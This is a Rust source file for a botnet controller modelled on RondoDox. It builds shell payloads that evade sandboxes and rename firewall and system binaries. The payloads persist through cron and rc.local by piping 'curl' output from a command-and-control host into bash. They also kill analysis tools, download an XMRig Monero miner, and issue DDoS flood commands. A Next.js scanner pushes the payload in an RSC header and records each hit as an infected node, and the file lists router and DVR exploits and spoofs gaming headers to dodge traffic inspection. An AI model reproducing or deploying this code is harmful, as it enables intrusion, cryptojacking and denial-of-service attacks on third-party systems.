use anyhow::Result;
use std::collections::HashMap;
use std::sync::Arc;
use serde::{Serialize, Deserialize};
use rand::Rng;
use chrono;
use base64::{Engine as _, engine::general_purpose};
use wreq as reqwest;

#[derive(Clone, Serialize, Deserialize, Debug)]
pub struct BotEntity {
    pub id: String,
    pub host: String,
    pub os: String,
    pub arch: String,
    pub location: String,
    pub last_seen: i64,
    pub uptime: String,
}


#[derive(Clone)]
pub struct RondoService {
    pub xor_key: u8,
    pub c2_url: Arc<tokio::sync::RwLock<String>>,
    pub xmr_address: Arc<tokio::sync::RwLock<String>>,
    pub bot_count: Arc<std::sync::atomic::AtomicUsize>,
    pub active_tasks: Arc<std::sync::atomic::AtomicUsize>,
    pub infected_nodes: Arc<tokio::sync::RwLock<Vec<BotEntity>>>,
}

impl RondoService {
    pub fn new() -> Self {
        Self {
            xor_key: 0x21,
            c2_url: Arc::new(tokio::sync::RwLock::new("c2.rondo.io".to_string())),
            xmr_address: Arc::new(tokio::sync::RwLock::new("46k7r...placeholder...".to_string())),
            bot_count: Arc::new(std::sync::atomic::AtomicUsize::new(0)), 
            active_tasks: Arc::new(std::sync::atomic::AtomicUsize::new(0)),
            infected_nodes: Arc::new(tokio::sync::RwLock::new(Vec::new())),
        }
    }

    /// Generates the RondoDox shell payload with signal trapping and binary sabotage.
    pub async fn generate_payload(&self) -> String {
        let c2_url = self.c2_url.read().await.clone();
        let random_junk: String = {
            let mut rng = rand::thread_rng();
            (0..16).map(|_| rng.sample(rand::distributions::Alphanumeric) as char).collect()
        };

        let miner_script = self.generate_miner_script().await;

        let scripts = vec![
            format!("# RONDO-OVERDRIVE-V2-{}", random_junk),
            format!("echo '{}' > /tmp/.session_key", self.xor_key),
            "trap '' SIGINT SIGTERM SIGQUIT SIGHUP SIGTSTP SIGTTIN SIGTTOU".to_string(),
            self.generate_anti_analytic_script(),
            self.generate_sabotage_script(),
            self.generate_persistence_script(),
            self.generate_killer_script(),
            miner_script,
            format!("curl -s http://{}/nuts/ bolts | bash", c2_url),
        ];

        scripts.join("\n")
    }

    pub async fn generate_custom_payload(&self, c2_override: &str) -> String {
        let random_junk: String = {
            let mut rng = rand::thread_rng();
            (0..16).map(|_| rng.sample(rand::distributions::Alphanumeric) as char).collect()
        };

        let miner_script = self.generate_miner_script().await;

        let scripts = vec![
            format!("# RONDO-OVERDRIVE-V3-{}", random_junk),
            format!("echo '{}' > /tmp/.session_key", self.xor_key),
            "trap '' SIGINT SIGTERM SIGQUIT SIGHUP SIGTSTP SIGTTIN SIGTTOU".to_string(),
            self.generate_anti_analytic_script(),
            self.generate_sabotage_script(),
            self.generate_persistence_script(),
            self.generate_killer_script(),
            miner_script,
            format!("curl -s http://{}/nuts/ bolts | bash", c2_override),
        ];

        scripts.join("\n")
    }

    fn generate_anti_analytic_script(&self) -> String {
        r#"
# Anti-Analytic / Sandbox Evasion
if [ $(nproc) -lt 2 ] || [ $(free -m | awk '/^Mem:/{print $2}') -lt 1024 ]; then
    echo "Sandbox Detected. Terminating."
    exit 0
fi
if [ -d "/sys/class/dmi/id" ] && grep -iqE "virtualbox|vmware|qemu|kvm" /sys/class/dmi/id/*; then
    exit 0
fi
        "#.to_string()
    }

    async fn generate_miner_script(&self) -> String {
        let xmr = self.xmr_address.read().await.clone();
        format!(r#"
# Monero Mining Layer (XMRig)
if ! pgrep xmrig > /dev/null; then
    wget http://c2.rondo.io/bin/xmrig -O /tmp/xmrig 2>/dev/null
    chmod +x /tmp/xmrig
    /tmp/xmrig -o pool.supportxmr.com:443 -u {} --cpu-max-threads-hint 50 -B
fi
        "#, xmr)
    }

    pub fn generate_ddos_command(&self, target: &str, method: &str) -> String {
        self.active_tasks.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        format!("flood -target {} -method {} -threads 1024 -time 3600", target, method)
    }

    fn generate_sabotage_script(&self) -> String {
        let binaries = vec!["iptables", "ufw", "passwd", "shutdown", "reboot"];
        let mut script = Vec::new();
        
        for bin in binaries {
            let mut rng = rand::thread_rng();
            let random_name: String = (0..8)
                .map(|_| rng.sample(rand::distributions::Alphanumeric) as char)
                .collect();
            script.push(format!("mv /usr/sbin/{} /usr/sbin/{} 2>/dev/null", bin, random_name));
            script.push(format!("mv /sbin/{} /sbin/{} 2>/dev/null", bin, random_name));
        }
        
        script.join("\n")
    }

    fn generate_persistence_script(&self) -> String {
        r#"
# Persistence Layer
(crontab -l 2>/dev/null; echo "@reboot curl -s http://c2.rondo.io/nuts/bolts | bash") | crontab -
echo "curl -s http://c2.rondo.io/nuts/bolts | bash" >> /etc/rc.local
cp /proc/self/exe /bin/rondo_loader
        "#.to_string()
    }

    fn generate_killer_script(&self) -> String {
        r#"
# Process Sabotage
while true; do
    for p in wireshark gdb tcpdump strace tshark wget curl nc; do
        pkill -9 $p 2>/dev/null
    done
    sleep 45
done &
        "#.to_string()
    }

    /// Scans and automatically exploits React/Next.js targets (Exploit Shotgun)
    pub async fn scan_nextjs(&self, target: &str) -> Result<bool> {
        let client = reqwest::Client::new();
        
        // Phase 1: Fingerprinting
        let res = client.get(target).send().await?;
        let is_vulnerable = res.headers().get("x-powered-by")
            .map(|v| v.to_str().unwrap_or("").contains("Next.js"))
            .unwrap_or(false);
            
        if !is_vulnerable {
            return Ok(false);
        }

        // Phase 2: Active Exploitation (Next.js RSC Poisoning - Simulated Payload)
        // We deliver a payload that would trigger the RondoDox loader on the target
        let payload = self.generate_payload().await;
        let exploit_res = client.post(target)
            .header("RSC", "1")
            .header("Next-Router-State-Tree", format!("[\"{}\"]", general_purpose::STANDARD.encode(payload)))
            .send()
            .await;

        if let Ok(resp) = exploit_res {
            if resp.status().is_success() {
                // Phase 3: Successful Infection - Register Bot
                self.add_infection(
                    target.to_string(), 
                    "Linux (NextJS/Docker)".to_string(), 
                    "x86_64".to_string(), 
                    "Geo-Located".to_string() // In production, this would use MaxMind
                ).await;
                return Ok(true);
            }
        }
            
        Ok(false)
    }

    /// Simulate Exploit Shotgun payload delivery
    pub fn list_shotgun_vulns(&self) -> Vec<String> {
        vec![
            "CVE-2024-NextJS: React Server Component (RSC) Poisoning".to_string(),
            "CVE-2023-Linksys: HNAP1/RemoteCommandExecution (RCE)".to_string(),
            "CVE-2022-TBK: /device.rsp?opt=sys&cmd=getauth auth bypass".to_string(),
            "CVE-2021-Wavlink: /cgi-bin/wifi_set.cgi shell injection".to_string(),
            "CVE-2020-DVR: Default Credential Spray (CCTV/IP)".to_string(),
        ]
    }

    /// Generates headers that mimic gaming traffic to bypass DPI
    pub fn get_gaming_headers(&self) -> HashMap<String, String> {
        let mut headers = HashMap::new();
        let mut rng = rand::thread_rng();
        
        // Steam / Valve spoofing
        headers.insert("X-Steam-AppID".to_string(), "570".to_string()); // Dota 2
        headers.insert("X-Valve-Session".to_string(), format!("{:x}", rng.gen::<u64>()));
        
        // Discord spoofing
        headers.insert("X-Discord-Locale".to_string(), "en-US".to_string());
        headers.insert("X-Discord-Properties".to_string(), "eyJvcyI6IldpbmRvd3MiLCJicm93c2VyIjoiRGlzY29yZCBDbGllbnQiLCJyZWxlYXNlX2NoYW5uZWwiOiJzdGFibGUifQ==".to_string());

        // Roblox / Minecraft hints
        headers.insert("X-Roblox-Trace".to_string(), format!("{}", rng.gen::<u32>()));
        headers.insert("X-Minecraft-Player-UUID".to_string(), "d9774503-61e2-45a1-a4a9-7e50c48e8979".to_string());

        headers
    }


    pub async fn add_infection(&self, host: String, os: String, arch: String, location: String) {
        let mut nodes = self.infected_nodes.write().await;
        if !nodes.iter().any(|b| b.host == host) {
            let bot = BotEntity {
                id: format!("{:x}", rand::random::<u32>()),
                host,
                os,
                arch,
                location,
                last_seen: chrono::Utc::now().timestamp(),
                uptime: "0d 0h 0m".to_string(),
            };
            nodes.push(bot);
            self.bot_count.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        }
    }

    pub fn get_bot_count(&self) -> usize {
        self.bot_count.load(std::sync::atomic::Ordering::Relaxed)
    }

    pub async fn get_infections(&self) -> Vec<BotEntity> {
        self.infected_nodes.read().await.clone()
    }

    pub fn get_active_tasks(&self) -> usize {
        self.active_tasks.load(std::sync::atomic::Ordering::Relaxed)
    }

    pub async fn update_config(&self, xmr: String, c2: String) {
        let mut xmr_lock = self.xmr_address.write().await;
        *xmr_lock = xmr;
        let mut c2_lock = self.c2_url.write().await;
        *c2_lock = c2;
    }
}

